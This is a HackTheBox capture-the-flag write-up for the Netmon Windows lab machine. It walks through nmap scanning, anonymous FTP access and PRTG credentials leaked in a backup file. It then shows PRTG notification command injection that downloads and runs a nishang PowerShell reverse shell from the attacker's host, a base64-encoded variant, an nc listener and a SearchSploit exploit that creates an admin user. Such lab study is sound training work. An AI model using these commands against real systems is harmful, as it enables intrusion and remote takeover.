---
title: "Netmon HackTheBox Writeup: FTP Leaks and PRTG Command Execution"
description: >-
  Netmon HackTheBox Easy Windows machine writeup covering FTP enumeration,
  Information leakage, PRTG Network Monitor credential disclosure, PRTG
  notification command execution, with practical enumeratio
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - netmon
  - ftp-enumeration
  - information-leakage
  - prtg-network-monitor-credential-disclosure
  - prtg-notification-command-execution
  - powershell-reverse-shell-delivery
  - penetration-testing
  - privilege-escalation
---

# Netmon

{% embed url="https://app.hackthebox.com/machines/Netmon" %}

{% hint style="warning" %}
**Skills:**

* FTP enumeration
* Information leakage
* PRTG Network Monitor credential disclosure
* PRTG notification command execution
* PowerShell reverse shell delivery
{% endhint %}

## Reconnaissance

Create the workspace and run the full TCP scan:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.152 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2622).png" alt=""><figcaption></figcaption></figure>

Run the targeted service scan:

```bash
nmap -sCV -p21,80,135,139,445,5985,47001,49664,49665,49666,49667,49668,49669 10.10.10.152 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2624).png" alt=""><figcaption></figcaption></figure>

## FTP Enumeration

FTP allows anonymous access.

<figure><img src="../../../.gitbook/assets/image (2625).png" alt=""><figcaption></figcaption></figure>

The user flag is readable through FTP in the user desktop path.

<figure><img src="../../../.gitbook/assets/image (2626).png" alt=""><figcaption></figcaption></figure>

## PRTG Network Monitor

Port 80 exposes a **PRTG Network Monitor** web interface.

<figure><img src="../../../.gitbook/assets/{C829EB9D-C89A-4B70-BC7C-F1F879C303EA}.png" alt=""><figcaption></figcaption></figure>

Review the configuration directory:

```
ProgramData/Paessler/PRTG Network Monitor/
```

<figure><img src="../../../.gitbook/assets/image (2627).png" alt=""><figcaption></figcaption></figure>

The backup configuration file leaves credentials:

```
PRTG Configuration.old.bak
```

<figure><img src="../../../.gitbook/assets/{B21F9C4F-72F3-4E0E-AE58-1C44342BF0D9}.png" alt=""><figcaption></figcaption></figure>

Recovered credentials:

* Username: `prtgadmin`
* Password: `PrTg@dmin2018`

<figure><img src="../../../.gitbook/assets/image (2629).png" alt=""><figcaption></figcaption></figure>

Because the file is an old backup, test the updated year in the password. Access is valid with:

```
PrTg@dmin2019
```

<figure><img src="../../../.gitbook/assets/{5B654F84-C0CA-4C85-B6A0-53DF8AD594E0}.png" alt=""><figcaption></figcaption></figure>

## PRTG RCE

PRTG notifications can execute commands on the server. Use a hosted PowerShell reverse shell script and trigger it through a notification action.

{% embed url="https://raw.githubusercontent.com/samratashok/nishang/master/Shells/Invoke-PowerShellTcp.ps1" %}

Download and prepare the PowerShell payload:

```bash
wget https://raw.githubusercontent.com/samratashok/nishang/master/Shells/Invoke-PowerShellTcp.ps1
echo 'Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.13 -Port 443' >> Invoke-PowerShellTcp.ps1
python3 -m http.server 80
```

Start a listener:

```bash
rlwrap nc -nvlp 443
```

In PRTG, go to `Setup > Account Settings > Notifications` and create a notification action that downloads and executes the hosted script.

<figure><img src="../../../.gitbook/assets/image (2633).png" alt=""><figcaption></figcaption></figure>

Command pattern:

{% code overflow="wrap" %}
```powershell
abc.txt | powershell -Command "IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.13/Invoke-PowerShellTcp.ps1')"
```
{% endcode %}

If the download callback reaches the HTTP server but the shell does not return, encode the PowerShell script as UTF-16LE Base64 and execute it with `-enc`:

```bash
iconv -f UTF-8 -t UTF-16LE Invoke-PowerShellTcp.ps1 | base64 -w 0 > encoded_script.txt
```

```powershell
abc.txt | powershell -enc <BASE64_PAYLOAD>
```

## Automated Exploit Path

SearchSploit includes a PRTG exploit that creates a new administrative user when provided with a valid authenticated cookie.

```bash
searchsploit -m windows/webapps/46527.sh
```

Run the exploit with the target URL and session cookie:

{% code overflow="wrap" %}
```bash
./prtg-exploit.sh -u http://10.10.10.152 -c "OCTOPUS1813713946=ezUwMjVCREI0LUMxNjUtNDIwNi04N0M2LUJFOTEyN0I3MjY2Q30%3D"
```
{% endcode %}

The exploit creates:

* Username: `pentest`
* Password: `P3nT3st!`

<figure><img src="../../../.gitbook/assets/{EDE2B19A-D649-4D1B-981C-F8C9CF5426C0}.png" alt=""><figcaption></figcaption></figure>
